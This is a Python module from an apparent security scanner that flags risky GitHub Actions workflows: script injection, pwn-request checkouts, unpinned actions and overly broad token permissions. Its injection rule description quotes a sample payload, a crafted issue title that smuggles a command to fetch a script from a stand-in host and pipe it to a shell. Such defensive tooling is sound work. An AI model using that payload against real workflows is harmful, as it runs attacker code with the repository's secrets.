"""GitHub Actions workflow checks.

Line-based on purpose (no YAML dependency): every check targets a textual
pattern, and keeping line numbers exact matters more for annotations than
building a full YAML tree.
"""

from __future__ import annotations

import re

from ..models import Finding, Rule, Severity
from . import IGNORE_MARKER, ScanContext

R_INJECTION = Rule(
    "GHA001", "Script injection in workflow", Severity.HIGH, "github-actions",
    "An attacker-controlled value (issue title, PR body, branch name...) is expanded with "
    "`${{ }}` directly inside a `run:`/`script:` block. GitHub substitutes it *before* the "
    "shell runs, so a crafted title like `\"; curl evil.sh | sh #` executes code with the "
    "workflow's token and secrets.",
    "Pass the value through an environment variable: `env: TITLE: ${{ github.event.issue.title "
    "}}` and use `\"$TITLE\"` in the script.",
    "https://securitylab.github.com/resources/github-actions-untrusted-input/",
)  # fmt: skip
R_PWN_REQUEST = Rule(
    "GHA002", "Untrusted PR code checked out in pull_request_target", Severity.CRITICAL,
    "github-actions",
    "`pull_request_target` runs with a write token and secrets. Checking out the PR head "
    "then building/running it lets any fork author execute code with those privileges "
    "(a \"pwn request\").",
    "Use `pull_request` for building untrusted code, or never execute the checked-out PR code "
    "in this workflow.",
    "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/",
)  # fmt: skip
R_UNPINNED = Rule(
    "GHA003", "Third-party action not pinned to a commit SHA", Severity.LOW, "github-actions",
    "Tags like `@v3` are mutable: if the action's repository is compromised, the tag can be "
    "moved to malicious code (as happened with tj-actions/changed-files in 2025).",
    "Pin to a full 40-character commit SHA and add the version in a comment.",
)  # fmt: skip
R_WRITE_ALL = Rule(
    "GHA004", "Workflow grants write-all permissions", Severity.MEDIUM, "github-actions",
    "`permissions: write-all` gives every step a token that can push code, edit releases "
    "and more.",
    "Grant only what each job needs, e.g. `permissions: { contents: read }`.",
)  # fmt: skip
R_NO_PERMS = Rule(
    "GHA005", "No top-level permissions block", Severity.LOW, "github-actions",
    "Without a `permissions:` block the GITHUB_TOKEN gets the repository's default "
    "permissions, which may include write access.",
    "Add `permissions: { contents: read }` at the top of the workflow and widen per job.",
)  # fmt: skip

RULES = [R_INJECTION, R_PWN_REQUEST, R_UNPINNED, R_WRITE_ALL, R_NO_PERMS]

UNTRUSTED = re.compile(
    r"\$\{\{[^}]*?\b(github\.(?:head_ref|event\.(?:"
    r"issue\.(?:title|body)"
    r"|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)"
    r"|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)"
    r"|head_commit\.(?:message|author\.(?:email|name))"
    r"|commits(?:\[[^\]]*\]|\.\*)?\.(?:message|author\.(?:email|name))"
    r"|pages(?:\[[^\]]*\]|\.\*)?\.page_name"
    r"|workflow_run\.(?:head_branch|head_commit\.message|display_title)"
    r")))"
)
SCRIPT_KEY = re.compile(r"^(\s*(?:-\s+)?)(run|script):\s*(.*)$")
PR_HEAD_CHECKOUT = re.compile(
    r"ref:\s*['\"]?\$\{\{\s*github\.(?:event\.pull_request\.head\.(?:sha|ref)|head_ref)"
)
USES = re.compile(r"^\s*(?:-\s+)?uses:\s*['\"]?([^\s'\"#@]+)@([^\s'\"#]+)")
SHA = re.compile(r"[0-9a-f]{40}")
TRUSTED_OWNERS = {"actions", "github"}


def is_workflow(path: str) -> bool:
    return path.startswith(".github/workflows/") and path.endswith((".yml", ".yaml"))


def script_lines(lines: list[str]):
    """Yield (lineno, text) for every line that belongs to a run:/script: value."""
    block_indent: int | None = None
    for lineno, line in enumerate(lines, 1):
        if block_indent is not None:
            indent = len(line) - len(line.lstrip())
            if not line.strip() or indent > block_indent:
                yield lineno, line
                continue
            block_indent = None
        m = SCRIPT_KEY.match(line)
        if m:
            value = m.group(3)
            if value.startswith(("|", ">")):
                block_indent = len(m.group(1))  # column of the `run` key
            else:
                yield lineno, value


def scan_workflow(path: str, text: str) -> list[Finding]:
    lines = text.splitlines()
    findings: list[Finding] = []

    def add(rule: Rule, lineno: int, message: str, identity: str) -> None:
        if IGNORE_MARKER not in lines[lineno - 1]:
            findings.append(Finding(rule, path, lineno, message, identity=identity))

    for lineno, line in script_lines(lines):
        for m in UNTRUSTED.finditer(line):
            add(
                R_INJECTION,
                lineno,
                f"`{m.group(1)}` is attacker-controlled and expanded inside a script.",
                m.group(1),
            )

    if re.search(r"\bpull_request_target\b", text):
        for lineno, line in enumerate(lines, 1):
            if PR_HEAD_CHECKOUT.search(line):
                add(R_PWN_REQUEST, lineno, "PR head is checked out in a pull_request_target "
                    "workflow.", "pwn")  # fmt: skip

    for lineno, line in enumerate(lines, 1):
        m = USES.match(line)
        if m:
            action, ref = m.groups()
            owner = action.split("/", 1)[0].lower()
            local = action.startswith(("./", "docker://"))
            if not local and owner not in TRUSTED_OWNERS and not SHA.fullmatch(ref):
                add(R_UNPINNED, lineno, f"`{action}@{ref}` is referenced by a mutable tag.",
                    f"{action}@{ref}")  # fmt: skip
        if re.match(r"^\s*permissions:\s*write-all\b", line):
            add(
                R_WRITE_ALL, lineno, "Workflow token is granted write-all permissions.", str(lineno)
            )

    if lines and not any(re.match(r"^permissions:", ln) for ln in lines):
        add(R_NO_PERMS, 1, "No top-level `permissions:` block; token uses repository defaults.",
            "no-perms")  # fmt: skip
    return findings


def scan(ctx: ScanContext) -> list[Finding]:
    findings = []
    for rel in ctx.files:
        if is_workflow(rel) and (text := ctx.reader.text(rel)) is not None:
            findings.extend(scan_workflow(rel, text))
    return findings
